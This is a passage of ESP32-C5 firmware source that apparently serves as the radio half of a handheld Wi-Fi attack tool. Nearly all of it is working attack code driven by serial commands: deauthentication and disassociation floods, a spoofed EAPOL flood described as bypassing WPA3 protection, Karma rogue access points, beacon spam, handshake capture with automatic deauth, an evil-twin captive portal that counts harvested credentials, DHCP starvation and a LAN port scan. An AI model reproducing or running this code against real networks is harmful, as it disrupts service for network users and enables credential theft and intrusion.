        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0,0,0,0,0,0,
        0,0,0,0,0,0,
        0x00, 0x00,
        0x07, 0x00
    };
    memcpy(f+10, bssid, 6);
    memcpy(f+16, bssid, 6);
    for (int i = 0; i < 16; i++) esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false);
}

// ══════════════════════════════════════════════════════════════════════════
//  doScan5  (filters 2.4GHz results out)
// ══════════════════════════════════════════════════════════════════════════
static void doScan5(Stream& reply) {
    // A prior KICK5/BADMSG5/CAP5 on 2.4GHz may have switched band mode.
    // Force 5G_ONLY here so this scan reliably finds 5GHz APs (the whole
    // reason this command exists is to hear what the S3 can't).
    esp_wifi_set_band_mode(WIFI_BAND_MODE_5G_ONLY);
    delay(20);
    int n = WiFi.scanNetworks(false /*sync*/, true /*hidden*/);
    for (int i = 0; i < n; i++) {
        int ch = WiFi.channel(i);
        if (ch <= 14) continue;
        uint8_t* b = WiFi.BSSID(i);
        String ssid = WiFi.SSID(i); if (ssid.length() == 0) ssid = "<hidden>";
        reply.printf("AP %02X:%02X:%02X:%02X:%02X:%02X %d %d %s\n",
                     b[0],b[1],b[2],b[3],b[4],b[5], ch, WiFi.RSSI(i), ssid.c_str());
    }
    WiFi.scanDelete();
    reply.println("END");
}

// ══════════════════════════════════════════════════════════════════════════
//  handleLine  -  dispatch one command line to the right handler
// ══════════════════════════════════════════════════════════════════════════
static void handleLine(char* line, Stream& reply) {

    // ── STOP works from any mode ──────────────────────────────────────────
    if (strncmp(line, "STOP", 4) == 0) {
        switch (g_mode) {
            case SNIFFING: case KARMAING: case CAPTURING: case RSSIING:
                esp_wifi_set_promiscuous_rx_cb(nullptr);
                esp_wifi_set_promiscuous(false);
                break;
            case PORTALING:
                if (g_portalWeb) { g_portalWeb->stop(); delete g_portalWeb; g_portalWeb = nullptr; }
                if (g_portalDns) { g_portalDns->stop(); delete g_portalDns; g_portalDns = nullptr; }
                WiFi.softAPdisconnect(true);
                WiFi.mode(WIFI_STA);
                esp_wifi_set_band_mode(WIFI_BAND_MODE_5G_ONLY);   // AP mode can reset this
                if (g_portalCustomHtml) { free(g_portalCustomHtml); g_portalCustomHtml = nullptr; }
                break;
            case LOADING_HTML:
                // STOP arrived mid-transfer - free the partial buffer rather
                // than leaking it; there's no portal to tear down yet.
                if (g_portalHtmlB64) { free(g_portalHtmlB64); g_portalHtmlB64 = nullptr; }
                g_portalHtmlB64Expect = g_portalHtmlB64Got = 0;
                break;
            case WEBUIING:
                if (g_uiWeb) { g_uiWeb->stop(); delete g_uiWeb; g_uiWeb = nullptr; }
                WiFi.softAPdisconnect(true);
                WiFi.mode(WIFI_STA);
                esp_wifi_set_band_mode(WIFI_BAND_MODE_5G_ONLY);
                break;
            case DHCPSTARVING:
                g_dhcpUdp.stop();
                WiFi.disconnect(); g_joinedNet = false;
                break;
            case HOSTSCANNING:
                WiFi.disconnect(); g_joinedNet = false;
                break;
            case KICKING:
            case BADMSGING:
                // No radio-side teardown needed - the loop() tail just stops
                // firing when we drop back to IDLE.
                break;
            default: break;
        }
        g_deauthing = false;
        g_mode = IDLE; g_reply = nullptr;
        reply.println("OK STOP");
        return;
    }

    // ── LOADING_NAMES: every incoming line is an SSID name ───────────────
    if (g_mode == LOADING_NAMES) {
        if (g_bspamN < MAX_BSPAM5) {
            snprintf(g_bspamNames[g_bspamN], 33, "%s", line);
            randMac5(g_bspamMacs[g_bspamN]);
            g_bspamN++;
        }
        if (g_bspamN >= g_bspamExpected) {
            g_bspamPos = 0; g_bspamSent = 0;
            g_bspamChanIdx = 0;
            esp_wifi_set_channel(CHAN5[0], WIFI_SECOND_CHAN_NONE);
            g_bspamLastHop = millis(); g_bspamLastReport = millis();
            g_mode = BSPAMMING;
            g_reply->printf("OK BSPAM GO %d\n", g_bspamN);
        }
        return;
    }

    // ── LOADING_HTML: every incoming line is a chunk of base64 HTML ──────
    // Accumulates chunks into g_portalHtmlB64 until g_portalHtmlB64Expect
    // chars have arrived, then decodes and starts the portal exactly like a
    // plain PORTAL5 - reusing startPortal5() so the reply line
    // ("OK PORTAL5 <ip>") and everything after it (PORTALSTAT/CRED) is
    // identical either way from the Cardputer's side.
    if (g_mode == LOADING_HTML) {
        size_t n = strlen(line);
        if (g_portalHtmlB64 && g_portalHtmlB64Got + n <= g_portalHtmlB64Expect) {
            memcpy(g_portalHtmlB64 + g_portalHtmlB64Got, line, n);
            g_portalHtmlB64Got += n;
        }
        if (g_portalHtmlB64Got >= g_portalHtmlB64Expect) {
            g_portalHtmlB64[g_portalHtmlB64Got] = 0;
            if (g_portalCustomHtml) { free(g_portalCustomHtml); g_portalCustomHtml = nullptr; }
            // Sized to what actually arrived (base64 decodes to ~3/4 its
            // input length), not PORTAL5_HTML_MAX - a small template only
            // ever costs a small allocation here.
            size_t decCap = (g_portalHtmlB64Got * 3) / 4 + 4;
            char* dec = (char*)malloc(decCap);
            size_t decLen = 0;
            bool ok = dec && mbedtls_base64_decode((unsigned char*)dec, decCap, &decLen,
                          (const unsigned char*)g_portalHtmlB64, g_portalHtmlB64Got) == 0;
            free(g_portalHtmlB64); g_portalHtmlB64 = nullptr;
            g_portalHtmlB64Expect = g_portalHtmlB64Got = 0;
            if (ok) { dec[decLen] = 0; g_portalCustomHtml = dec; }
            else if (dec) { free(dec); }
            // g_mode is still LOADING_HTML here - startPortal5() sets it to
            // PORTALING itself, same as it does for the plain PORTAL5 path.
            startPortal5(g_portalHtmlSsid, reply);
        }
        return;
    }

    // ── Busy guard: reject new commands during streaming modes ────────────
    if (g_mode != IDLE) {
        reply.println("ERR busy");
        return;
    }

    // ── Idle command dispatch ─────────────────────────────────────────────
    if (strncmp(line, "PING", 4) == 0) { reply.println("PONG"); return; }

    if (strncmp(line, "SCAN5", 5) == 0) { doScan5(reply); return; }

    if (strncmp(line, "DEAUTH5", 7) == 0) {
        char mac[24]; int ch = 0;
        if (sscanf(line+7, "%23s %d", mac, &ch) == 2 &&
            parseMac(mac, g_target) && ch > 0) {
            g_targetCh = ch; g_deauthing = true;
            g_deauthSent = 0; g_deauthLastReport = millis();
            g_reply = &reply;              // needed for DEAUTH <count> heartbeat
            setBandForCh(ch);
            esp_wifi_set_channel(g_targetCh, WIFI_SECOND_CHAN_NONE);
            reply.printf("OK DEAUTH %s\n", mac);
        } else { reply.println("ERR badargs"); }
        return;
    }

    // KICK5 <bssid> <targetMac> <ch> - unicast deauth+disassoc flood to one
    // client. Runs continuously until STOP. Works on both bands.
    if (strncmp(line, "KICK5", 5) == 0) {
        char bmac[24], tmac[24]; int ch = 0;
        if (sscanf(line+5, "%23s %23s %d", bmac, tmac, &ch) == 3 &&
            parseMac(bmac, g_kickBssid) && parseMac(tmac, g_kickTarget) && ch > 0) {
            g_kickCh = ch;
            g_kickSent = 0; g_kickLastReport = millis();
            setBandForCh(ch);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            g_mode = KICKING; g_reply = &reply;
            reply.printf("OK KICK5 %s\n", tmac);
        } else { reply.println("ERR badargs"); }
        return;
    }

    // BADMSG5 <bssid> <targetMac> <ch> - spoofed EAPOL Msg1 flood to one
    // client. Bypasses PMF/WPA3 (rides inside a data frame, not management).
    if (strncmp(line, "BADMSG5", 7) == 0) {
        char bmac[24], tmac[24]; int ch = 0;
        if (sscanf(line+7, "%23s %23s %d", bmac, tmac, &ch) == 3 &&
            parseMac(bmac, g_badmsgBssid) && parseMac(tmac, g_badmsgTarget) && ch > 0) {
            g_badmsgCh = ch;
            g_badmsgSent = 0; g_badmsgLastReport = millis();
            setBandForCh(ch);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            g_mode = BADMSGING; g_reply = &reply;
            reply.printf("OK BADMSG5 %s\n", tmac);
        } else { reply.println("ERR badargs"); }
        return;
    }

    if (strncmp(line, "SNIFF5", 6) == 0) {
        g_sniffHead = g_sniffTail = 0; g_sniffSeenN = 0;
        g_chan5Idx = 0;
        esp_wifi_set_channel(CHAN5[0], WIFI_SECOND_CHAN_NONE);
        esp_wifi_set_promiscuous_rx_cb(sniff5Cb);
        esp_wifi_set_promiscuous(true);
        g_sniff5LastHop = millis();
        g_mode = SNIFFING; g_reply = &reply;
        reply.println("OK SNIFF5");
        return;
    }

    if (strncmp(line, "KARMA5", 6) == 0) {
        g_karmaHead = g_karmaTail = 0; g_karmaHeardN = 0;
        randMac5(g_karmaBssid);
        g_chan5Idx = 0; g_karmaCurCh = CHAN5[0];
        esp_wifi_set_channel(CHAN5[0], WIFI_SECOND_CHAN_NONE);
        esp_wifi_set_promiscuous_rx_cb(karma5Cb);
        esp_wifi_set_promiscuous(true);
        g_karma5LastHop = millis();
        g_mode = KARMAING; g_reply = &reply;
        reply.println("OK KARMA5");
        return;
    }

    if (strncmp(line, "CAP5", 4) == 0) {
        char mac[24]; int ch = 0;
        if (sscanf(line+4, "%23s %d", mac, &ch) == 2 &&
            parseMac(mac, g_cap5Target) && ch > 0) {
            g_cap5Head = g_cap5Tail = 0;
            g_cap5Ch = (uint8_t)ch;
            setBandForCh(ch);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            esp_wifi_set_promiscuous_rx_cb(cap5Cb);
            esp_wifi_set_promiscuous(true);
            // Fire first auto-deauth after 1s (give promiscuous a moment to settle)
            g_cap5LastDeauth = millis() - 3000;
            g_mode = CAPTURING; g_reply = &reply;
            reply.println("OK CAP5");
        } else { reply.println("ERR badargs"); }
        return;
    }

    if (strncmp(line, "RSSI5", 5) == 0) {
        char mac[24]; int ch = 0;
        if (sscanf(line + 5, "%23s %d", mac, &ch) == 2 &&
            parseMac(mac, g_rssi5Bssid) && ch > 0) {
            g_rssi5Ch = (uint8_t)ch;
            g_rssi5Val = -127; g_rssi5Have = false;
            g_rssi5LastReport = 0;
            // No radioBegin() here - it would disconnect any active STA and
            // takes 100+ms; just switch band + channel and turn promiscuous on.
            setBandForCh(ch);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            esp_wifi_set_promiscuous_rx_cb(rssi5Cb);
            esp_wifi_set_promiscuous(true);
            g_mode = RSSIING; g_reply = &reply;
            reply.println("OK RSSI5");
        } else { reply.println("ERR badargs"); }
        return;
    }

    if (strncmp(line, "BSPAM5", 6) == 0) {
        int count = 0;
        sscanf(line+6, " %d", &count);
        if (count > 0 && count <= MAX_BSPAM5) {
            g_bspamN = 0; g_bspamExpected = count;
            g_mode = LOADING_NAMES; g_reply = &reply;
            reply.println("OK BSPAM READY");
        } else { reply.println("ERR badargs"); }
        return;
    }

    if (strncmp(line, "EAPOL5", 6) == 0) {
        uint8_t bssid[6]; int ch = 0; char mac[24];
        if (sscanf(line+6, "%23s %d", mac, &ch) == 2 &&
            parseMac(mac, bssid) && ch > 0) {
            setBandForCh(ch);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            // Data frame carrying 802.1X EAPOL-Logoff
            uint8_t f[64]; uint16_t n = 0;
            uint8_t src[6]; randMac5(src);
            const uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
            f[n++]=0x08; f[n++]=0x01;           // data, to-DS
            f[n++]=0x00; f[n++]=0x00;           // duration
            memcpy(f+n, bssid, 6); n+=6;        // addr1 = BSSID (AP)
            memcpy(f+n, src,   6); n+=6;        // addr2 = spoofed STA
            memcpy(f+n, bcast, 6); n+=6;        // addr3 = dest
            f[n++]=0x00; f[n++]=0x00;           // seq
            f[n++]=0xAA; f[n++]=0xAA; f[n++]=0x03; // LLC/SNAP
            f[n++]=0x00; f[n++]=0x00; f[n++]=0x00;
            f[n++]=0x88; f[n++]=0x8E;           // ethertype EAPOL
            f[n++]=0x01; f[n++]=0x02;           // version=1, type=Logoff
            f[n++]=0x00; f[n++]=0x00;           // length=0
            for (int i = 0; i < 4; i++) esp_wifi_80211_tx(WIFI_IF_STA, f, n, false);
            reply.println("OK EAPOL5");
        } else { reply.println("ERR badargs"); }
        return;
    }

    // Must be checked BEFORE the plain "PORTAL5" match below, since
    // strncmp(line, "PORTAL5", 7) would also match a "PORTAL5HTML ..." line.
    // Argument order is <b64len> THEN <ssid> (not the other way round) -
    // b64len is a plain number so it's safe to parse as one token, whereas
    // the SSID is "rest of the line" and may itself contain spaces (same
    // rule the plain PORTAL5 handler below follows), so it has to come last.
    if (strncmp(line, "PORTAL5HTML", 11) == 0) {
        const char* p = line + 11; while (*p == ' ') p++;
        unsigned b64len = 0;
        while (*p >= '0' && *p <= '9') { b64len = b64len * 10 + (unsigned)(*p - '0'); p++; }
        while (*p == ' ') p++;
        char ssid[33] = ""; snprintf(ssid, sizeof(ssid), "%s", p[0] ? p : "Free 5G WiFi");
        if (b64len > 0 && b64len <= PORTAL5_HTML_B64_MAX) {
            if (g_portalHtmlB64) { free(g_portalHtmlB64); g_portalHtmlB64 = nullptr; }
            g_portalHtmlB64 = (char*)malloc(b64len + 1);
            if (g_portalHtmlB64) {
                g_portalHtmlB64Expect = b64len; g_portalHtmlB64Got = 0;
                snprintf(g_portalHtmlSsid, sizeof(g_portalHtmlSsid), "%s", ssid);
                g_mode = LOADING_HTML; g_reply = &reply;
                reply.println("OK PORTAL5HTML READY");
            } else {
                reply.println("ERR nomem");
            }
        } else {
            reply.println("ERR badargs");
        }
        return;
    }

    if (strncmp(line, "PORTAL5", 7) == 0 && (line[7] == ' ' || line[7] == '\0')) {
        const char* p = line + 7; while (*p == ' ') p++;
        char ssid[33] = ""; snprintf(ssid, sizeof(ssid), "%s", p[0] ? p : "Free 5G WiFi");
        startPortal5(ssid, reply);
        return;
    }

    if (strncmp(line, "WEBUI5", 6) == 0) {
        // Same fixed SSID/password as the Cardputer's own 2.4GHz Web UI
        // (see wifiWebUi() in tool_wifi_net.cpp) rather than a MAC-suffixed
        // open network - a phone then sees one "CardLAB" network regardless
        // of which band it prefers, same dual-band-router mirroring Evil
        // portal already does, and it's WPA2-secured like the 2.4GHz side.
        snprintf(g_webui5Ssid, sizeof(g_webui5Ssid), "CardLAB");
        WiFi.mode(WIFI_AP);
        WiFi.softAP(g_webui5Ssid, "cardlab-admin", CHAN5_NONDFS[0]);
        g_uiWeb = new WebServer(80);
        g_uiWeb->on("/", webui5Root);
        g_uiWeb->on("/scan", webui5Scan);
        g_uiWeb->begin();
        g_webuiLastReport = millis();
        g_mode = WEBUIING; g_reply = &reply;
        reply.printf("OK WEBUI5 %s %s\n", g_webui5Ssid, WiFi.softAPIP().toString().c_str());
        return;
    }

    if (strncmp(line, "JOIN5", 5) == 0) {
        // Format: `JOIN5 <ssid> <pass> [ch]`  (ch optional for backward compat).
        // The Cardputer knows the target's channel from its picker, so it
        // sends it explicitly - lets the C5 lock the right band before the
        // scan+connect, which is more reliable than AUTO on the C5.
        // Rest-of-line parsing: ssid, then pass (which may be empty),
        // then optional channel as a trailing integer token.
        char ssid[33] = ""; char pass[65] = ""; int targetCh = 0;
        const char* p = line + 5; while (*p == ' ') p++;
        int i = 0; while (*p && *p != ' ' && i < 32) ssid[i++] = *p++; ssid[i] = 0;
        while (*p == ' ') p++;
        // Copy pass, but check if it ends in " <num>" (channel)
        const char* passStart = p;
        // Find last space; if what follows is all digits, treat as channel
        const char* lastSpace = strrchr(passStart, ' ');
        if (lastSpace && lastSpace > passStart) {
            const char* maybeCh = lastSpace + 1;
            bool allDigits = *maybeCh != 0;
            for (const char* q = maybeCh; *q; q++) if (*q < '0' || *q > '9') { allDigits = false; break; }
            if (allDigits) {
                targetCh = atoi(maybeCh);
                int passLen = (int)(lastSpace - passStart);
                if (passLen > 64) passLen = 64;
                memcpy(pass, passStart, passLen); pass[passLen] = 0;
            }
        }
        if (!targetCh) snprintf(pass, sizeof(pass), "%s", passStart);

        WiFi.mode(WIFI_STA);
        // Lock band mode based on the target channel. If not provided, fall
        // back to AUTO (may work; unreliable on this C5 core - so we ship
        // the channel from the Cardputer whenever we have it).
        if (targetCh > 0) setBandForCh(targetCh);
        else esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
        delay(20);
        if (pass[0]) WiFi.begin(ssid, pass); else WiFi.begin(ssid);
        uint32_t start = millis();
        while (millis() - start < 15000 && WiFi.status() != WL_CONNECTED) delay(50);
        if (WiFi.status() == WL_CONNECTED) {
            g_joinedNet = true;
            reply.printf("OK JOIN5 %s\n", WiFi.localIP().toString().c_str());
        } else {
            WiFi.disconnect(); g_joinedNet = false;
            reply.println("ERR JOIN5 TIMEOUT");
        }
        return;
    }

    if (strncmp(line, "DHCPSTARVE5", 11) == 0) {
        if (!g_joinedNet) { reply.println("ERR notjoined"); return; }
        g_dhcpUdp.begin(68);
        g_dhcpSent = 0; g_dhcpLastReport = millis();
        g_mode = DHCPSTARVING; g_reply = &reply;
        reply.println("OK DHCPSTARVE5");
        return;
    }

    if (strncmp(line, "HOSTSCAN5", 9) == 0) {
        if (!g_joinedNet) { reply.println("ERR notjoined"); return; }
        g_hostScanHost = 1;
        g_mode = HOSTSCANNING; g_reply = &reply;
        reply.println("OK HOSTSCAN5");
        return;
    }

    reply.println("ERR unknown");
}

// ══════════════════════════════════════════════════════════════════════════
//  setup
// ══════════════════════════════════════════════════════════════════════════
void setup() {
    Serial.begin(115200);
    // Bigger than the default (256B) RX ring: PORTAL5HTML streams up to 128KB
    // template as ~440 back-to-back 80-char base64 lines with no per-chunk
    // ack (same open-loop send BSPAM5's SSID batch already uses, just at
    // higher volume) - this gives the receive side enough slack to not drop
    // bytes while handleLine()/pumpLine() works through what's already
    // queued. Must be set before begin().
    Link.setRxBufferSize(2048);
    Link.begin(C5_LINK_BAUD, SERIAL_8N1, C5_LINK_RX, C5_LINK_TX);
    radioBegin();
    Link.println("C5 READY");
    Serial.println("C5 READY - commands: PING / SCAN5 / DEAUTH5 <bssid> <ch> / "
                   "KICK5 <bssid> <mac> <ch> / BADMSG5 <bssid> <mac> <ch> / "
                   "SNIFF5 / KARMA5 / CAP5 <bssid> <ch> / BSPAM5 <n> / "
                   "EAPOL5 <bssid> <ch> / PORTAL5 <ssid> / PORTAL5HTML <b64len> <ssid> / "
                   "WEBUI5 / JOIN5 <ssid> <pass> / DHCPSTARVE5 / HOSTSCAN5 / "
                   "RSSI5 <bssid> <ch> / STOP");
}

// Reads one command line from `in`, dispatches to handleLine() with `in` as
// the reply target. Responses always go back to the same port the command
// came in on - so PING/SCAN5/etc. work identically over Link UART and USB.
static void pumpLine(Stream& in, char* buf, int& n, int cap) {
    while (in.available()) {
        char c = (char)in.read();
        if (c == '\n' || c == '\r') {
            if (n > 0) { buf[n] = 0; handleLine(buf, in); n = 0; }
        } else if (n < cap - 1) {
            buf[n++] = c;
        }
    }
}

// ══════════════════════════════════════════════════════════════════════════
//  loop  -  state machine + command intake
// ══════════════════════════════════════════════════════════════════════════
void loop() {
    static char linkBuf[96]; static int linkN = 0;
    static char usbBuf[96];  static int usbN  = 0;
    pumpLine(Link,   linkBuf, linkN, sizeof(linkBuf));
    pumpLine(Serial, usbBuf,  usbN,  sizeof(usbBuf));

    switch (g_mode) {

        // ── SNIFFING: drain ring → send unique DEV lines ─────────────────
        case SNIFFING: {
            while (g_sniffTail != g_sniffHead) {
                Sight5& s = g_sniffRing[g_sniffTail];
                g_sniffTail = (g_sniffTail + 1) % SNIFF_RING;
                // Send each unique MAC only once
                bool seen = false;
                for (int i = 0; i < g_sniffSeenN; i++)
                    if (memcmp(g_sniffSeenMac[i], s.mac, 6) == 0) { seen = true; break; }
                if (!seen && g_sniffSeenN < 64) {
                    memcpy(g_sniffSeenMac[g_sniffSeenN++], s.mac, 6);
                    g_reply->printf("DEV %02X:%02X:%02X:%02X:%02X:%02X %d %s\n",
                        s.mac[0],s.mac[1],s.mac[2],s.mac[3],s.mac[4],s.mac[5],
                        s.rssi, s.ssid);
                }
            }
            if (millis() - g_sniff5LastHop > 300) {
                g_chan5Idx = (g_chan5Idx + 1) % NCHAN5;
                esp_wifi_set_channel(CHAN5[g_chan5Idx], WIFI_SECOND_CHAN_NONE);
                g_sniff5LastHop = millis();
            }
            break;
        }

        // ── KARMAING: answer probe requests, stream new SSIDs ────────────
        case KARMAING: {
            uint8_t frame[128];
            while (g_karmaTail != g_karmaHead) {
                KarmaProbe& r = g_karmaRing[g_karmaTail];
                g_karmaTail = (g_karmaTail + 1) % KARMA_RING;
                // Respond: probe response + beacon
                uint16_t l = buildProbeResp5(frame, g_karmaBssid, r.mac, r.ssid, r.ch);
                esp_wifi_80211_tx(WIFI_IF_STA, frame, l, false);
                l = buildBeacon5(frame, g_karmaBssid, r.ssid, r.ch);
                esp_wifi_80211_tx(WIFI_IF_STA, frame, l, false);
                // Report new SSID to Cardputer
                bool isNew = true;
                for (int i = 0; i < g_karmaHeardN; i++)
                    if (strcmp(g_karmaHeard[i], r.ssid) == 0) { isNew = false; break; }
                if (isNew && g_karmaHeardN < 16) {
                    snprintf(g_karmaHeard[g_karmaHeardN++], 33, "%s", r.ssid);
                    g_reply->printf("HEARD %s\n", r.ssid);
                }
            }
            if (millis() - g_karma5LastHop > 250) {
                g_chan5Idx = (g_chan5Idx + 1) % NCHAN5;
                g_karmaCurCh = CHAN5[g_chan5Idx];
                esp_wifi_set_channel(g_karmaCurCh, WIFI_SECOND_CHAN_NONE);
                g_karma5LastHop = millis();
            }
            break;
        }

        // ── CAPTURING: auto-deauth + drain EAPOL ring ────────────────────
        case CAPTURING: {
            // Periodic gentle deauth to trigger client reconnects (handshake replay)
            if (millis() - g_cap5LastDeauth > 4000) {
                uint8_t f[26];
                const uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
                uint16_t fl = buildDeauth5(f, g_cap5Target, bcast, 7);
                for (int i = 0; i < 4; i++) esp_wifi_80211_tx(WIFI_IF_STA, f, fl, false);
                g_cap5LastDeauth = millis();
            }
            // Hex-encode and forward captured EAPOL frames to Cardputer
            while (g_cap5Tail != g_cap5Head) {
                Cap5Frame& cf = g_cap5Ring[g_cap5Tail];
                g_cap5Tail = (g_cap5Tail + 1) % CAP5_RING;
                g_reply->printf("EAPOL %d ", cf.len);
                for (int i = 0; i < cf.len; i++) g_reply->printf("%02X", cf.data[i]);
                g_reply->println();
            }
            break;
        }

        // ── BSPAMMING: inject beacons round-robin across 5GHz channels ───
        case BSPAMMING: {
            if (g_bspamN > 0) {
                uint8_t frame[128];
                uint16_t len = buildBeacon5(frame,
                                            g_bspamMacs[g_bspamPos],
                                            g_bspamNames[g_bspamPos],
                                            CHAN5[g_bspamChanIdx]);
                esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
                g_bspamSent++;
                g_bspamPos = (g_bspamPos + 1) % g_bspamN;
            }
            if (millis() - g_bspamLastHop > 400) {
                g_bspamChanIdx = (g_bspamChanIdx + 1) % NCHAN5;
                esp_wifi_set_channel(CHAN5[g_bspamChanIdx], WIFI_SECOND_CHAN_NONE);
                g_bspamLastHop = millis();
            }
            // Heartbeat to Cardputer so it can update its counter display
            if (millis() - g_bspamLastReport > 1000) {
                g_reply->printf("BEACON %lu\n", (unsigned long)g_bspamSent);
                g_bspamLastReport = millis();
            }
            break;
        }

        // ── RSSIING: report latest beacon RSSI for one BSSID ─────────────
        case RSSIING: {
            if (millis() - g_rssi5LastReport > 250) {
                if (g_rssi5Have)
                    g_reply->printf("RSSI %d\n", (int)g_rssi5Val);
                g_rssi5LastReport = millis();
            }
            break;
        }

        // ── PORTALING: serve the captive portal, heartbeat status ────────
        case PORTALING: {
            // Drain several DNS queries per loop tick (GhostESP-style) so
            // captive probes don't time out while HTTP is busy.
            if (g_portalDns) for (int i = 0; i < 3; i++) g_portalDns->processNextRequest();
            if (g_portalWeb) g_portalWeb->handleClient();
            if (millis() - g_portalLastReport > 1000) {
                int cli = (int)WiFi.softAPgetStationNum();
                wifi_sta_list_t list;
                memset(&list, 0, sizeof(list));
                if (esp_wifi_ap_get_sta_list(&list) == ESP_OK && (int)list.num > cli)
                    cli = (int)list.num;
                g_reply->printf("PORTALSTAT %lu %lu %d\n",
                    (unsigned long)g_portalHits, (unsigned long)g_portalCreds, cli);
                g_portalLastReport = millis();
            }
            break;
        }

        // ── WEBUIING: serve the status/scan page, heartbeat client count ─
        case WEBUIING: {
            g_uiWeb->handleClient();
            if (millis() - g_webuiLastReport > 1000) {
                g_reply->printf("WEBUI5STAT %d\n", WiFi.softAPgetStationNum());
                g_webuiLastReport = millis();
            }
            break;
        }

        // ── DHCPSTARVING: flood DISCOVERs with random chaddr ─────────────
        case DHCPSTARVING: {
            uint8_t p[300]; memset(p, 0, sizeof(p));
            p[0] = 0x01; p[1] = 0x01; p[2] = 0x06;
            uint32_t xid = esp_random(); memcpy(p + 4, &xid, 4);
            p[10] = 0x80;
            for (int i = 0; i < 6; i++) p[28 + i] = (uint8_t)esp_random();
            p[236] = 0x63; p[237] = 0x82; p[238] = 0x53; p[239] = 0x63;
            int o = 240;
            p[o++] = 53; p[o++] = 1; p[o++] = 1;
            p[o++] = 55; p[o++] = 3; p[o++] = 1; p[o++] = 3; p[o++] = 6;
            p[o++] = 0xFF;
            g_dhcpUdp.beginPacket(IPAddress(255, 255, 255, 255), 67);
            g_dhcpUdp.write(p, o);
            if (g_dhcpUdp.endPacket()) g_dhcpSent++;
            if (millis() - g_dhcpLastReport > 250) {
                g_reply->printf("DHCP %lu\n", (unsigned long)g_dhcpSent);
                g_dhcpLastReport = millis();
            }
            break;
        }

        // ── HOSTSCANNING: one host per tick, 5 quick TCP connects each ────
        // (Same blocking-connect-with-short-timeout approach the Cardputer's
        // own 2.4GHz host scan already uses - a few hundred ms per host is
        // an accepted cost there, so it's consistent here too.)
        case HOSTSCANNING: {
            if (g_hostScanHost <= 254) {
                IPAddress me = WiFi.localIP();
                IPAddress target(me[0], me[1], me[2], g_hostScanHost);
                uint16_t mask = 0;
                for (int pi = 0; pi < HOSTSCAN5_NPORTS; pi++) {
                    WiFiClient c;
                    if (c.connect(target, HOSTSCAN5_PORTS[pi], 120)) { mask |= (1 << pi); c.stop(); }
                }
                if (mask) {
                    // Look up the MAC out of lwIP's ARP cache (the TCP connect()
                    // above already caused it to resolve if the host is up).
                    // Line format: HOST <ip> <portmask> <mac|------>
                    // The mac is a required 4th token for the Cardputer's KICK5
                    // wiring - if lwIP hasn't cached one, send "------".
                    char macStr[20] = "------";
                    ip4_addr_t addr; addr.addr = (uint32_t)target;
                    struct netif* nf = netif_default;
                    if (nf) {
                        struct eth_addr* eth = nullptr;
                        const ip4_addr_t* ipret = nullptr;
                        if (etharp_find_addr(nf, &addr, &eth, &ipret) >= 0 && eth) {
                            snprintf(macStr, sizeof(macStr), "%02X:%02X:%02X:%02X:%02X:%02X",
                                     eth->addr[0], eth->addr[1], eth->addr[2],
                                     eth->addr[3], eth->addr[4], eth->addr[5]);
                        }
                    }
                    g_reply->printf("HOST %s %u %s\n", target.toString().c_str(), mask, macStr);
                }
                g_hostScanHost++;
                if (g_hostScanHost > 254) { g_reply->println("HOSTDONE"); g_mode = IDLE; g_reply = nullptr; }
            }
            break;
        }

        default: break;
    }

    // Continuous DEAUTH5 injection runs in IDLE mode only
    // (CAP5 does its own auto-deauth inside CAPTURING above)
    if (g_mode == IDLE && g_deauthing && g_targetCh > 0) {
        esp_wifi_set_channel(g_targetCh, WIFI_SECOND_CHAN_NONE);
        sendDeauth(g_target);
        g_deauthSent += 16;   // sendDeauth() bursts 16 frames per call
        if (g_reply && millis() - g_deauthLastReport > 1000) {
            g_reply->printf("DEAUTH %lu\n", (unsigned long)g_deauthSent);
            g_deauthLastReport = millis();
        }
        delay(5);
    }

    // KICKING - unicast deauth+disassoc to one client, continuous until STOP
    if (g_mode == KICKING) {
        uint8_t f[26];
        uint16_t fl = buildUnicastDeauth5(f, g_kickBssid, g_kickTarget, 7);
        for (int burst = 0; burst < 8; burst++) {
            esp_wifi_80211_tx(WIFI_IF_STA, f, fl, false); g_kickSent++;
            f[0] = 0xA0; f[24] = 5;    // flip to disassoc
            esp_wifi_80211_tx(WIFI_IF_STA, f, fl, false); g_kickSent++;
            f[0] = 0xC0; f[24] = 7;    // back to deauth for next round
        }
        if (millis() - g_kickLastReport > 250) {
            g_reply->printf("KICK %lu\n", (unsigned long)g_kickSent);
            g_kickLastReport = millis();
        }
    }

    // BADMSGING - spoofed EAPOL Message 1 flood, continuous until STOP
    if (g_mode == BADMSGING) {
        uint8_t f[140];
        uint16_t fl = buildBadMsg5(f, g_badmsgBssid, g_badmsgTarget);
        for (int burst = 0; burst < 4; burst++) {
            esp_wifi_80211_tx(WIFI_IF_STA, f, fl, false); g_badmsgSent++;
        }
        if (millis() - g_badmsgLastReport > 250) {
            g_reply->printf("BADMSG %lu\n", (unsigned long)g_badmsgSent);
            g_badmsgLastReport = millis();
        }
    }
}
